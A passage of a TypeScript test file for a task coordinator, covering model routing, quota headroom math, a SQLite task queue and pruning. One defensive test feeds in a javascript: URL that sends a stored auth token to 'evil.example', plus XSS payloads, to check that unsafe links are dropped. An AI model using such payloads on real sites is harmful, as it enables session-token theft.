import { describe, it } from 'node:test';
import assert from 'node:assert/strict';
import path from 'node:path';
import { DatabaseSync } from 'node:sqlite';
import ky from 'ky';
import { ConfigStore } from '../../src/config/store.js';
import { parseRawEnv } from '../../src/config/registry.js';
import { AppDatabase } from '../../src/storage/db.js';
import { SentryStateManager } from '../../src/sentry/state.js';
import { QuotaEvaluator } from '../../src/sentry/evaluator.js';
import { ConnectRpcQuotaClient, extractCliJsonPayload } from '../../src/sentry/client.js';
import type { QuotaSnapshot } from '../../src/sentry/models.js';
import { createNotifier } from '../../src/notify/factory.js';
import type { DispatchStatusUpdate, InfoNotice } from '../../src/notify/types.js';
import {
  warnLegacyGithubToken,
  buildContinuationBranchName,
  calculateEffectiveHeadroomPercent,
  evaluateModelDispatchEligibility,
  resolveConcreteModelId,
  resolvePoolGroupForModelOrNull,
  TaskQueue,
  TaskExecutor,
  Coordinator,
  RemoteSwarmRunner,
} from '../../src/coordinator/index.js';
import { clampPollTimeoutMs } from '../../src/coordinator/coordinator.js';
import { createBurnKickTracker } from '../../src/coordinator/burnKick.js';
import { computeDispatchForecast } from '../../src/coordinator/forecast.js';
import { RegistrationTokenError } from '../../src/coordinator/runnerRegistry.js';
import { MAX_REGISTRATION_TOKEN_TTL_MS } from '../../src/shared/contracts.js';
import { CANONICAL_AGY_MODELS } from '../../src/shared/models.js';
import { parseRunnerCliArgs } from '../../src/runner-cli.js';
import { capOutput, OUTPUT_CAP } from '../../src/coordinator/queue.js';
import type { Logger } from '../../src/logs/logger.js';
import { createLogger, logger } from '../../src/logs/logger.js';
import {
  DiscordNotifier,
  createDispatchModal,
  createRepoSelectMenu,
} from '../../src/notify/adapters/discord.js';
import { startWebServer, closeWebServer } from '../../src/web/server.js';
import { makeTempDir, withTempDir, createMemorySink } from '../e2e/harness/index.js';
import { DEFAULT_NOTIFICATION_TYPES } from '../../src/shared/notificationKinds.js';

const bareGitArgs = (args: readonly string[]): string[] => {
  let index = 0;
  while (args[index] === '-c' && index + 1 < args.length) index += 2;
  return args.slice(index);
};

const withQueue = <T>(
  prefix: string,
  fn: (ctx: { dir: string; dbPath: string; db: AppDatabase; queue: TaskQueue }) => Promise<T> | T
): Promise<T> =>
  withTempDir(prefix, async (dir) => {
    const dbPath = path.join(dir, 'test.db');
    const db = new AppDatabase(dbPath);
    const queue = new TaskQueue(db);
    try {
      return await fn({ dir, dbPath, db, queue });
    } finally {
      try {
        db.close();
      } catch {}
    }
  });

const withCoordinator = <T>(
  prefix: string,
  config:
    | ConstructorParameters<typeof ConfigStore>[1]
    | ((dir: string) => ConstructorParameters<typeof ConfigStore>[1]),
  fn: (ctx: {
    dir: string;
    dbPath: string;
    db: AppDatabase;
    store: ConfigStore;
    coordinator: Coordinator;
  }) => Promise<T> | T
): Promise<T> =>
  withTempDir(prefix, async (dir) => {
    const dbPath = path.join(dir, 'test.db');
    const db = new AppDatabase(dbPath);
    const resolvedConfig = typeof config === 'function' ? config(dir) : config;
    const store = new ConfigStore(db, resolvedConfig);
    const coordinator = new Coordinator({ configStore: store });
    try {
      return await fn({ dir, dbPath, db, store, coordinator });
    } finally {
      try {
        db.close();
      } catch {}
    }
  });

describe('Unit & Integration Tests: Task Coordinator, Model Routing & Pull-Runner Swarm', () => {
  describe('1. Explicit Model Selection & Pool-Targeted Quota Math', () => {
    it('resolves explicit model IDs and pool group shorthands without magic auto-routing', () => {
      assert.equal(resolveConcreteModelId(undefined, 'gemini-4-argon'), 'gemini-4-argon');
      assert.equal(resolveConcreteModelId('auto', 'gemini-4-argon'), 'gemini-4-argon');
      assert.equal(resolveConcreteModelId('claude-opus-5-5', 'gemini-4-argon'), 'claude-opus-5-5');
      assert.equal(resolveConcreteModelId('claude', 'gemini-4-argon'), 'claude-sonnet-5-5');
      assert.equal(resolveConcreteModelId('gemini', 'gemini-4-argon'), 'gemini-helium');
      // Helium is now the gemini pool default; Hydrogen's xhigh suffix still collapses to the base id.
      assert.equal(
        resolveConcreteModelId('gemini-4-hydrogen-xhigh', 'gemini-4-argon'),
        'gemini-4-hydrogen'
      );
      // The configured default is user input too: `agy --model claude` is not a model id.
      assert.equal(resolveConcreteModelId(undefined, 'gemini'), 'gemini-helium');
      assert.equal(resolveConcreteModelId(undefined, 'claude'), 'claude-sonnet-5-5');
      assert.equal(resolveConcreteModelId('3p'), 'claude-sonnet-5-5');
      // Neon bills Hydrogen, so a dispatch against it draws that pool's headroom.
      assert.equal(resolvePoolGroupForModelOrNull('gemini-4-neon'), 'gemini');
    });

    it('ignores a disabled short-term bucket and floors the effective headroom', () => {
      assert.equal(
        calculateEffectiveHeadroomPercent({
          remainingFraction: 0.8,
          shortTerm: {
            bucketId: '3p-5h',
            displayName: '5-Hour',
            remainingFraction: 0,
            disabled: true,
          },
        }),
        80
      );
      // 0.29 * 100 is 28.999… in floating point and must still read 29.
      assert.equal(calculateEffectiveHeadroomPercent({ remainingFraction: 0.29 }), 29);
    });

    it('calculates effectiveHeadroomPercent as min(weekly, 5h shortTerm)', () => {
      const pool: QuotaSnapshot = {
        poolId: 'claude',
        poolGroup: 'claude',
        displayName: 'Claude 5.5 / Opus',
        remainingFraction: 0.75,
        resetTime: new Date(Date.now() + 86400000).toISOString(),
        hoursUntilReset: 24,
        models: ['Claude Sonnet 5.5'],
        weekly: {
          bucketId: '3p-weekly',
          displayName: 'Weekly',
          remainingFraction: 0.75,
          resetTime: new Date(Date.now() + 86400000).toISOString(),
          hoursUntilReset: 24,
        },
        shortTerm: {
          bucketId: '3p-5h',
          displayName: '5-Hour',
          remainingFraction: 0.06,
          resetTime: new Date(Date.now() + 3600000).toISOString(),
          hoursUntilReset: 1,
        },
      };

      assert.equal(calculateEffectiveHeadroomPercent(pool), 6);
    });

    it('evaluates safety floor strictly against the selected model pool (blocking low Claude while allowing healthy Argon)', () => {
      const pools: QuotaSnapshot[] = [
        {
          poolId: 'claude',
          poolGroup: 'claude',
          displayName: 'Claude 5.5',
          remainingFraction: 0.04,
          resetTime: new Date(Date.now() + 14400000).toISOString(),
          hoursUntilReset: 4,
          models: ['Claude Opus 5.5'],
        },
        {
          poolId: 'gemini',
          poolGroup: 'gemini',
          displayName: 'Gemini 4 Argon',
          remainingFraction: 0.85,
          resetTime: new Date(Date.now() + 86400000).toISOString(),
          hoursUntilReset: 24,
          models: ['Gemini 4 Argon'],
        },
      ];

      const claudeCheck = evaluateModelDispatchEligibility({
        requestedModel: 'claude-opus-5-5-high',
        pools,
        minDispatchHeadroomPercent: 10,
      });
      assert.equal(claudeCheck.allowed, false);
      assert.equal(claudeCheck.code, 'OVERAGE_PROTECTION_TRIGGERED');
      assert.equal(claudeCheck.poolGroup, 'claude');
      assert.equal(claudeCheck.effectiveHeadroomPercent, 4);

      const argonCheck = evaluateModelDispatchEligibility({
        requestedModel: 'gemini-4-argon-high',
        pools,
        minDispatchHeadroomPercent: 10,
      });
      assert.equal(argonCheck.allowed, true);
      assert.equal(argonCheck.poolGroup, 'gemini');
      assert.equal(argonCheck.effectiveHeadroomPercent, 85);
    });

    it('enforces P2 Opportunistic Quota-Burn conditions (inside the 12h default window, >=30%)', () => {
      const buildPools = (hoursUntilReset: number): QuotaSnapshot[] => [
        {
          poolId: 'gemini',
          poolGroup: 'gemini',
          displayName: 'Gemini 4 Argon',
          remainingFraction: 0.65,
          resetTime: new Date(Date.now() + hoursUntilReset * 3600000).toISOString(),
          hoursUntilReset,
          models: ['Gemini 4 Argon'],
        },
      ];

      // 13h out is still outside the built-in 12h window, so the task stays queued.
      const notYetCheck = evaluateModelDispatchEligibility({
        requestedModel: 'gemini-4-argon-high',
        scheduleMode: 'pre_reset',
        pools: buildPools(13),
      });
      assert.equal(notYetCheck.allowed, false);
      assert.equal(notYetCheck.code, 'QUOTA_BURN_CONDITIONS_NOT_MET');

      // At 3h the default 12h window has opened, and 65% clears the 30% burn floor.
      const readyCheck = evaluateModelDispatchEligibility({
        requestedModel: 'gemini-4-argon-high',
        scheduleMode: 'pre_reset',
        pools: buildPools(3),
      });
      assert.equal(readyCheck.allowed, true);

      const narrowedCheck = evaluateModelDispatchEligibility({
        requestedModel: 'gemini-4-argon-high',
        scheduleMode: 'pre_reset',
        pools: buildPools(3),
        quotaBurnMaxHours: 2,
      });
      assert.equal(narrowedCheck.allowed, false);
      assert.equal(narrowedCheck.code, 'QUOTA_BURN_CONDITIONS_NOT_MET');
    });
  });

  describe('2. SQLite Task Queue Routing & Lease Reaping', () => {
    it('enqueues and claims tasks in FIFO order and updates status cleanly', () => {
      return withQueue('orch_queue_', ({ queue }) => {
        const t1 = queue.enqueue({
          repositoryName: 'agylity',
          prompt: 'First task',
          scheduleMode: 'immediate',
          cascade: [{ model: 'gemini-4-hydrogen', effort: 'high' }],
        });
        const t2 = queue.enqueue({
          repositoryName: 'agylity',
          prompt: 'Second task',
          scheduleMode: 'immediate',
          cascade: [{ model: 'gemini-4-argon', effort: 'high' }],
        });

        const claimed1 = queue.claimNext({
          runnerId: 'runner-docker-1',
        });
        assert.equal(claimed1?.id, t1.id);
        assert.equal(claimed1?.status, 'claimed');

        // A runner holds one task at a time, so the second stays queued while the first is live.
        const refused = queue.claimNext({
          runnerId: 'runner-docker-1',
        });
        assert.equal(refused, null);
        assert.equal(queue.getTask(t2.id)?.status, 'queued');

        queue.updateTaskStatus(t1.id, {
          status: 'completed',
          runnerId: 'runner-docker-1',
          branchName: 'antigravity/task-hotfix',
          durationMs: 1250,
        });

        const claimed2 = queue.claimNext({
          runnerId: 'runner-docker-1',
        });
        assert.equal(claimed2?.id, t2.id);

        const finalTask = queue.getTask(t1.id);
        assert.equal(finalTask?.branchName, 'antigravity/task-hotfix');
        assert.equal(finalTask?.status, 'completed');

        const workers = queue.runners.listRunners();
        assert.equal(workers.length, 1);
      });
    });

    it('serializes stacked runs of the same originId across runners while allowing other origins on the same repo', () => {
      return withQueue('orch_origin_serial_', ({ queue }) => {
        const hunt1 = queue.enqueue({
          repositoryId: 'agylity',
          repositoryName: 'agylity',
          tier: 'routine',
          originId: 'rt-bug-hunt',
          prompt: 'Bug hunt run 1',
          scheduleMode: 'immediate',
          cascade: [{ model: 'gemini-4-hydrogen', effort: 'high' }],
        });
        const hunt2 = queue.enqueue({
          repositoryId: 'agylity',
          repositoryName: 'agylity',
          tier: 'routine',
          originId: 'rt-bug-hunt',
          prompt: 'Bug hunt run 2',
          scheduleMode: 'immediate',
          cascade: [{ model: 'gemini-4-hydrogen', effort: 'high' }],
        });
        const docsRun = queue.enqueue({
          repositoryId: 'agylity',
          repositoryName: 'agylity',
          tier: 'routine',
          originId: 'rt-docs-audit',
          prompt: 'Docs audit run 1',
          scheduleMode: 'immediate',
          cascade: [{ model: 'gemini-4-hydrogen', effort: 'high' }],
        });

        const claimed1 = queue.claimNext({ runnerId: 'runner-1' });
        assert.equal(claimed1?.id, hunt1.id);

        const claimed2 = queue.claimNext({ runnerId: 'runner-2' });
        assert.equal(claimed2?.id, docsRun.id);

        const blocked = queue.claimNext({ runnerId: 'runner-3' });
        assert.equal(blocked, null);
        assert.equal(queue.getTask(hunt2.id)?.status, 'queued');

        queue.updateTaskStatus(hunt1.id, {
          status: 'completed',
          runnerId: 'runner-1',
          durationMs: 500,
        });

        const claimed3 = queue.claimNext({ runnerId: 'runner-3' });
        assert.equal(claimed3?.id, hunt2.id);
      });
    });

    it('refuses to push a claimed or executing task back to queued or claimed through a runner report', () => {
      return withQueue('orch_no_pushback_', ({ queue }) => {
        const task = queue.enqueue({
          repositoryId: 'agylity',
          repositoryName: 'agylity',
          prompt: 'Pushback target',
          scheduleMode: 'immediate',
          cascade: [{ model: 'gemini-4-hydrogen', effort: 'high' }],
        });

        const claimed = queue.claimNext({ runnerId: 'runner-1' });
        assert.equal(claimed?.id, task.id);
        assert.equal(claimed?.status, 'claimed');

        const demoted = queue.updateTaskStatus(task.id, { status: 'queued', runnerId: 'runner-1' });
        assert.equal(demoted?.applied, false);
        assert.equal(queue.getTask(task.id)?.status, 'claimed');

        const reclaimed = queue.updateTaskStatus(task.id, {
          status: 'claimed',
          runnerId: 'runner-1',
        });
        assert.equal(reclaimed?.applied, false);
        assert.equal(queue.getTask(task.id)?.status, 'claimed');

        const settled = queue.updateTaskStatus(task.id, {
          status: 'completed',
          runnerId: 'runner-1',
          durationMs: 500,
        });
        assert.equal(settled?.applied, true);
        assert.equal(queue.getTask(task.id)?.status, 'completed');
      });
    });

    it('keeps the stored identity of an unrestricted registered runner across a claim', () => {
      return withQueue('orch_runner_identity_', ({ queue }) => {
        queue.runners.registerRunnerHeartbeat({
          runnerId: 'runner-open',
          labels: [],
          repositories: [],
        });

        queue.claimNext({
          runnerId: 'runner-open',
          labels: ['gpu'],
          repositories: ['repo-a'],
        });

        const runner = queue.runners.getRunner('runner-open');
        assert.deepEqual(runner?.labels, []);
        assert.deepEqual(runner?.repositories, []);
      });
    });

    it('floors a fractional listTasks limit and falls back to the default on NaN', () => {
      return withQueue('orch_list_limit_', ({ queue }) => {
        for (const prompt of ['First', 'Second', 'Third']) {
          queue.enqueue({
            repositoryName: 'agylity',
            prompt,
            scheduleMode: 'immediate',
            cascade: [{ model: 'gemini-4-argon', effort: 'high' }],
          });
        }

        // SQLite rejects a REAL LIMIT, so 2.5 must be floored rather than passed through.
        assert.equal(queue.listTasks({ limit: 2.5 }).length, 2);

        // NaN must not reach SQL either: it falls back to the default page size.
        const fallback = queue.listTasks({ limit: Number.NaN });
        assert.equal(fallback.length, 3);
      });
    });

    it('drops a link a runner could not have opened', () => {
      return withQueue('orch_link_scheme_', ({ queue }) => {
        const task = queue.enqueue({
          repositoryName: 'agylity',
          prompt: 'report links',
          cascade: [{ model: 'gemini-4-argon', effort: 'high' }],
        });
        queue.claimNext({ runnerId: 'runner-1', runnerName: 'r', labels: [], repositories: [] });

        queue.updateTaskStatus(task.id, {
          status: 'completed',
          runnerId: 'runner-1',
          prUrl: 'javascript:fetch("//evil.example/" + localStorage.agylity_auth_token)',
          issueUrls: [
            'javascript:alert(document.domain)',
            'data:text/html,<script>alert(1)</script>',
            'https://github.com/OtterBoops/agylity/issues/1',
          ],
        });

        const stored = queue.getTask(task.id);
        assert.equal(stored?.prUrl, undefined);
        assert.deepEqual(stored?.issueUrls, ['https://github.com/OtterBoops/agylity/issues/1']);

        const second = queue.enqueue({
          repositoryName: 'agylity',
          prompt: 'report a real link',
          cascade: [{ model: 'gemini-4-argon', effort: 'high' }],
        });
        queue.claimNext({ runnerId: 'runner-2', runnerName: 'r', labels: [], repositories: [] });
        queue.updateTaskStatus(second.id, {
          status: 'completed',
          runnerId: 'runner-2',
          prUrl: 'https://github.com/OtterBoops/agylity/pull/7',
        });
        assert.equal(
          queue.getTask(second.id)?.prUrl,
          'https://github.com/OtterBoops/agylity/pull/7'
        );
      });
    });

    it('bounds the attempt bookkeeping no matter what a caller writes', () => {
      return withQueue('orch_attempt_bounds_', ({ queue }) => {
        const row = queue.createBacklogTask({
          title: 'Bounds',
          prompt: 'P',
          repositoryId: 'agylity',
          maxAttempts: -1,
        });
        assert.equal(row.maxAttempts, 1, 'an item always allows at least one attempt');

        for (const patch of [
          { attemptCount: -5 },
          { attemptCount: Number.NaN },
          { attemptCount: Number.POSITIVE_INFINITY },
          { maxAttempts: 0 },
          { maxAttempts: -3 },
          { attemptCount: 2.7 },
        ]) {
          const updated = queue.updateBacklogTask(row.id, patch);
          assert.ok(updated);
          assert.ok(
            updated.attemptCount >= 0,
            `${JSON.stringify(patch)} left ${updated.attemptCount}`
          );
          assert.ok(Number.isInteger(updated.attemptCount), 'attempts are whole');
          assert.ok(
            updated.maxAttempts >= 1,
            `${JSON.stringify(patch)} left ${updated.maxAttempts}`
          );
        }
      });
    });

    it('holds its status-transition invariants across every from/to/runner combination', () => {
      return withQueue('orch_status_matrix_', ({ db, queue }) => {
        const statuses = [
          'queued',
          'claimed',
          'executing',
          'completed',
          'failed',
          'aborted',
          'no_changes',
        ] as const;
        const terminal = new Set(['completed', 'failed', 'aborted', 'no_changes']);

        const rowIn = (status: string): string => {
          const task = queue.enqueue({
            repositoryName: 'agylity',
            prompt: `row ${status}`,
            cascade: [{ model: 'gemini-4-argon', effort: 'high' }],
          });
          if (status !== 'queued') {
            db.getRawDb()
              .prepare('UPDATE swarm_tasks SET status = ?, runner_id = ? WHERE id = ?')
              .run(status, 'runner-own', task.id);
          }
          return task.id;
        };

        for (const from of statuses) {
          for (const to of statuses) {
            for (const runnerId of [undefined, 'runner-own', 'runner-other']) {
              const id = rowIn(from);
              const before = queue.getTask(id)!.status;
              const result = queue.updateTaskStatus(id, { status: to, runnerId });
              const after = queue.getTask(id)!.status;
              const applied = Boolean(result?.applied);

              if (!applied) {
                assert.equal(after, before, `${from}->${to} (${runnerId}) was refused but changed`);
                continue;
              }
              assert.equal(after, to, `${from}->${to} (${runnerId}) reported applied`);
              assert.equal(terminal.has(from), false, `${from} is terminal and must not move`);
              assert.notEqual(runnerId, 'runner-other', 'a foreign runner must be refused');
            }
          }
        }
      });
    });

    it('searches title, repository, origin title and model, and treats % as a literal', () => {
      return withQueue('orch_list_search_', ({ queue }) => {
        const migrated = queue.enqueue({
          repositoryName: 'agylity',
          title: 'Quarterly migration',
          prompt: 'move the schema',
          cascade: [{ model: 'gemini-4-argon', effort: 'high' }],
        });
        queue.enqueue({
          repositoryName: 'Nebula',
          title: 'Chart cleanup',
          prompt: 'quarterly prompt-only term',
          cascade: [{ model: 'gemini-4-argon', effort: 'high' }],
        });
        const percentRow = queue.enqueue({
          repositoryName: 'agylity',
          title: 'Latency 99% fixup',
          prompt: 'investigate p99',
          originTitle: 'Issue about zebras',
          cascade: [{ model: 'gemini-4-argon', effort: 'high' }],
        });
        const modelRow = queue.enqueue({
          repositoryName: 'agylity',
          title: 'Model swap',
          prompt: 'retry with another model',
          cascade: [{ model: 'claude-opus-5-5', effort: 'high' }],
        });

        const byTitle = queue.listTasks({ q: 'quarterly' });
        assert.deepEqual(
          byTitle.map((t) => t.title),
          ['Quarterly migration']
        );
        assert.equal(queue.countTasks({ q: 'quarterly' }), 1);

        assert.deepEqual(
          queue.listTasks({ q: 'NEBULA' }).map((t) => t.title),
          ['Chart cleanup']
        );

        assert.deepEqual(
          queue.listTasks({ q: 'opus' }).map((t) => t.id),
          [modelRow.id]
        );

        assert.deepEqual(
          queue.listTasks({ q: 'zebras' }).map((t) => t.id),
          [percentRow.id]
        );
        assert.equal(queue.listTasks({ q: 'prompt-only' }).length, 0);

        // An unescaped `%` would match every row; the literal must match only the row containing it.
        const percent = queue.listTasks({ q: '%' });
        assert.deepEqual(
          percent.map((t) => t.title),
          ['Latency 99% fixup']
        );
        assert.equal(queue.countTasks({ q: '%' }), 1);
        // `_` is the other LIKE wildcard and must be escaped the same way.
        assert.equal(queue.listTasks({ q: '_' }).length, 0);

        // taskNumber is an exact row match, not a pattern.
        assert.deepEqual(
          queue.listTasks({ taskNumber: migrated.taskNumber }).map((t) => t.id),
          [migrated.id]
        );
        assert.equal(queue.countTasks({ taskNumber: migrated.taskNumber }), 1);
        // A non-finite number is ignored rather than coerced to a task_number of 0.
        assert.equal(queue.listTasks({ taskNumber: Number.NaN }).length, 4);
      });
    });

    it('pages with offset while countTasks keeps the full match count', () => {
      return withQueue('orch_list_offset_', ({ queue }) => {
        const created: string[] = [];
        for (const title of ['Alpha', 'Bravo', 'Charlie', 'Delta']) {
          created.push(
            queue.enqueue({
              repositoryName: 'agylity',
              title: `Searchable ${title}`,
              prompt: `body ${title}`,
              cascade: [{ model: 'gemini-4-argon', effort: 'high' }],
            }).id
          );
        }

        const newestFirst = [...created].reverse();
        assert.deepEqual(
          queue.listTasks({ q: 'Searchable' }).map((t) => t.id),
          newestFirst
        );
        assert.equal(queue.countTasks({ q: 'Searchable' }), 4);

        const page = queue.listTasks({ q: 'Searchable', limit: 2, offset: 1 });
        assert.deepEqual(
          page.map((t) => t.id),
          newestFirst.slice(1, 3)
        );

        // A negative offset is clamped to 0 rather than rejected by SQLite.
        assert.deepEqual(
          queue.listTasks({ q: 'Searchable', limit: 2, offset: -5 }).map((t) => t.id),
          newestFirst.slice(0, 2)
        );
        // An offset past the end is an empty page, not an error.
        assert.equal(queue.listTasks({ q: 'Searchable', offset: 99 }).length, 0);
      });
    });

    it('splits backlog rows into active and finished scopes and counts each side', () => {
      return withQueue('orch_backlog_scope_', ({ queue }) => {
        const pending = queue.createBacklogTask({
          title: 'Pending work',
          prompt: 'ship the parser',
          repositoryId: 'agylity',
        });
        const completed = queue.createBacklogTask({
          title: 'Completed work',
          prompt: 'nightly sweep',
          repositoryId: 'nebula',
        });
        const canceled = queue.createBacklogTask({
          title: 'Canceled work',
          prompt: 'dropped idea',
          repositoryId: 'agylity',
        });
        const failed = queue.createBacklogTask({
          title: 'Failed work',
          prompt: 'retry later',
          repositoryId: 'agylity',
        });
        queue.updateBacklogTask(completed.id, { status: 'completed' });
        queue.updateBacklogTask(canceled.id, { status: 'canceled' });
        queue.updateBacklogTask(failed.id, { status: 'failed' });

        assert.equal(queue.listBacklogTasks().length, 4);
        assert.deepEqual(
          queue.listBacklogTasks({ scope: 'active' }).map((row) => row.id),
          [pending.id, failed.id]
        );
        assert.deepEqual(
          queue.listBacklogTasks({ scope: 'finished' }).map((row) => row.id),
          [canceled.id, completed.id]
        );
        assert.deepEqual(
          queue.listBacklogTasks({ scope: 'active', status: 'failed' }).map((row) => row.id),
          [failed.id]
        );

        assert.equal(queue.countBacklogTasks(), 4);
        assert.equal(queue.countBacklogTasks({ scope: 'active' }), 2);
        assert.equal(queue.countBacklogTasks({ scope: 'finished' }), 2);
        assert.equal(queue.countBacklogTasks({ status: 'canceled' }), 1);
        assert.equal(queue.countBacklogTasks({ scope: 'active', status: 'completed' }), 0);
      });
    });

    it('searches backlog title, prompt and repository with literal wildcards', () => {
      return withQueue('orch_backlog_search_', ({ queue }) => {
        const byTitle = queue.createBacklogTask({
          title: 'Refactor parser',
          prompt: 'move tokens',
          repositoryId: 'agylity',
        });
        const byPrompt = queue.createBacklogTask({
          title: 'Flake hunt',
          prompt: 'nightly sweep',
          repositoryId: 'nebula',
        });
        const literalPercent = queue.createBacklogTask({
          title: 'Latency 99% regression',
          prompt: 'profile p99',
          repositoryId: 'agylity',
        });

        assert.deepEqual(
          queue.listBacklogTasks({ q: 'PARSER' }).map((row) => row.id),
          [byTitle.id]
        );
        assert.deepEqual(
          queue.listBacklogTasks({ q: 'NEBULA' }).map((row) => row.id),
          [byPrompt.id]
        );
        assert.deepEqual(
          queue.listBacklogTasks({ q: 'nightly' }).map((row) => row.id),
          [byPrompt.id]
        );
        // An unescaped `%` would match every row; the literal must match only the row carrying it.
        assert.deepEqual(
          queue.listBacklogTasks({ q: '%' }).map((row) => row.id),
          [literalPercent.id]
        );
        // `_` is the other LIKE wildcard and stays literal here too.
        assert.equal(queue.listBacklogTasks({ q: '_' }).length, 0);
        assert.equal(queue.countBacklogTasks({ q: 'nightly' }), 1);
      });
    });

    it('pages backlog rows by limit and offset while the count stays whole', () => {
      return withQueue('orch_backlog_offset_', ({ queue }) => {
        const created: string[] = [];
        for (const title of ['Alpha', 'Bravo', 'Charlie', 'Delta']) {
          const row = queue.createBacklogTask({
            title,
            prompt: `body ${title}`,
            repositoryId: 'agylity',
          });
          queue.updateBacklogTask(row.id, { status: 'completed' });
          created.push(row.id);
        }

        const newestFirst = [...created].reverse();
        assert.deepEqual(
          queue.listBacklogTasks({ scope: 'finished' }).map((row) => row.id),
          newestFirst
        );
        assert.deepEqual(
          queue.listBacklogTasks({ scope: 'finished', limit: 2, offset: 1 }).map((row) => row.id),
          newestFirst.slice(1, 3)
        );
        // An offset without a limit still pages rather than returning the whole table.
        assert.deepEqual(
          queue.listBacklogTasks({ scope: 'finished', offset: 2 }).map((row) => row.id),
          newestFirst.slice(2)
        );
        assert.equal(queue.listBacklogTasks({ scope: 'finished', offset: 99 }).length, 0);
        assert.equal(queue.countBacklogTasks({ scope: 'finished' }), 4);
      });
    });

    it('clears every finished backlog row and leaves active work alone', () => {
      return withQueue('orch_backlog_clear_', ({ queue }) => {
        const active = queue.createBacklogTask({
          title: 'Active',
          prompt: 'P',
          repositoryId: 'agylity',
        });
        const completed = queue.createBacklogTask({
          title: 'Completed',
          prompt: 'P',
          repositoryId: 'agylity',
        });
        const canceled = queue.createBacklogTask({
          title: 'Canceled',
          prompt: 'P',
          repositoryId: 'agylity',
        });
        queue.updateBacklogTask(completed.id, { status: 'completed' });
        queue.updateBacklogTask(canceled.id, { status: 'canceled' });

        assert.equal(queue.clearFinishedBacklogTasks(), 2);
        assert.deepEqual(
          queue.listBacklogTasks().map((row) => row.id),
          [active.id]
        );
        assert.equal(queue.clearFinishedBacklogTasks(), 0);
      });
    });

    it('derives the queue title from the prompt when no title is supplied', () => {
      return withQueue('orch_title_enqueue_', ({ queue }) => {
        const cascade = [{ model: 'gemini-4-argon', effort: 'high' }] as const;

        // The dashboard row and the branch/commit/PR surfaces share one title, so a dispatch prompt written as a Markdown heading must land as the readable title, markers stripped.
        const derived = queue.enqueue({
          repositoryName: 'agylity',
          prompt: '## Fix the parser\n\nThe body is not the title.',
          cascade,
        });
        assert.equal(derived.title, 'Fix the parser');

        const explicit = queue.enqueue({
          repositoryName: 'agylity',
          title: 'Explicit queue title',
          prompt: '## Ignored heading\n\nbody',
          cascade,
        });
        assert.equal(explicit.title, 'Explicit queue title');

        const blank = queue.enqueue({
          repositoryName: 'agylity',
          prompt: '   \n\n\t',
          cascade,
        });
        assert.equal(blank.title, 'Untitled task');
      });
    });

    it('maps a legacy blank-title row through the shared title helper', () => {
      return withQueue('orch_title_legacy_', ({ db, queue }) => {
        const cascade = [{ model: 'gemini-4-argon', effort: 'high' }] as const;
        const markdown = queue.enqueue({
          repositoryName: 'agylity',
          title: 'Placeholder',
          prompt: '## Fix the parser\n\nbody',
          cascade,
        });
        const empty = queue.enqueue({
          repositoryName: 'agylity',
          title: 'Placeholder',
          prompt: '   ',
          cascade,
        });

        // Rows written before every task carried a title store an empty string, not NULL.
        const blankTitle = db.getRawDb().prepare('UPDATE swarm_tasks SET title = ? WHERE id = ?');
        blankTitle.run('', markdown.id);
        blankTitle.run('', empty.id);

        assert.equal(queue.getTask(markdown.id)?.title, 'Fix the parser');
        assert.equal(queue.getTask(empty.id)?.title, 'Untitled task');
      });
    });
  });

  describe('2b. Pruning keeps the proof a backlog origin settled', () => {
    it('does not prune a terminal task whose backlog origin is still dispatched', () => {
      return withQueue('orch_prune_origin_', ({ queue }) => {
        const origin = queue.createBacklogTask({
          title: 'Sync docs',
          prompt: 'Do the thing',
          repositoryId: 'agylity',
        });
        queue.updateBacklogTask(origin.id, { status: 'dispatched' });

        const linked = queue.enqueue({
          repositoryName: 'agylity',
          prompt: 'Linked run',
          scheduleMode: 'immediate',
          cascade: [{ model: 'gemini-4-hydrogen', effort: 'high' }],
          tier: 'backlog',
          originId: origin.id,
        });
        const loose = queue.enqueue({
          repositoryName: 'agylity',
          prompt: 'Loose run',
          scheduleMode: 'immediate',
          cascade: [{ model: 'gemini-4-hydrogen', effort: 'high' }],
        });

        queue.updateTaskStatus(linked.id, { status: 'completed', durationMs: 10 });
        queue.updateTaskStatus(loose.id, { status: 'completed', durationMs: 10 });

        queue.pruneOldTasks(0);

        // The origin is still 'dispatched', so its terminal row is the reconciler's only evidence.
        assert.ok(queue.getTask(linked.id));
        assert.equal(queue.getTask(loose.id), undefined);
      });
    });

    it('does not prune a terminal task whose backlog origin is paused', () => {
      return withQueue('orch_prune_origin_paused_', ({ queue }) => {
        const origin = queue.createBacklogTask({
          title: 'Paused sync docs',
          prompt: 'Do the paused thing',
          repositoryId: 'agylity',
        });
        queue.updateBacklogTask(origin.id, { status: 'paused' });

        const linked = queue.enqueue({
          repositoryName: 'agylity',
          prompt: 'Paused linked run',
          scheduleMode: 'immediate',
          cascade: [{ model: 'gemini-4-hydrogen', effort: 'high' }],
          tier: 'backlog',
          originId: origin.id,
        });
        const loose = queue.enqueue({
          repositoryName: 'agylity',
          prompt: 'Loose run',
          scheduleMode: 'immediate',
          cascade: [{ model: 'gemini-4-hydrogen', effort: 'high' }],
        });

        queue.updateTaskStatus(linked.id, { status: 'completed', durationMs: 10 });
        queue.updateTaskStatus(loose.id, { status: 'completed', durationMs: 10 });

        queue.pruneOldTasks(0);

        // reconcileBacklogOrigins inspects both 'dispatched' and 'paused' origins.
        assert.ok(queue.getTask(linked.id));
        assert.equal(queue.getTask(loose.id), undefined);
      });
    });

    it('protects a terminal task referenced by a routine last_task_id from pruning', () => {
      return withQueue('orch_prune_routine_', ({ queue }) => {
        const routine = queue.createRoutineTask({
          title: 'Routine',
          prompt: 'Do routine work',
          repositoryId: 'agylity',
          cascade: [{ model: 'gemini-4-argon', effort: 'high' }],
        });
        const referenced = queue.enqueue({
          repositoryName: 'agylity',
          prompt: 'Referenced routine run',
          tier: 'routine',
          originId: routine.id,
          cascade: [{ model: 'gemini-4-argon', effort: 'high' }],
        });
        queue.updateRoutineTask(routine.id, { lastTaskId: referenced.id });
        const unreferenced = queue.enqueue({
          repositoryName: 'agylity',
          prompt: 'Unreferenced routine run',
          tier: 'routine',
          originId: routine.id,
          cascade: [{ model: 'gemini-4-argon', effort: 'high' }],
        });

        queue.updateTaskStatus(referenced.id, { status: 'completed', durationMs: 10 });
        queue.updateTaskStatus(unreferenced.id, { status: 'completed', durationMs: 10 });
        queue.pruneOldTasks(0);

        assert.ok(queue.getTask(referenced.id), 'last_task_id must never dangle');
        assert.equal(queue.getTask(unreferenced.id), undefined);
        assert.equal(queue.getRoutineTask(routine.id)?.lastTaskId, referenced.id);
      });
    });
  });

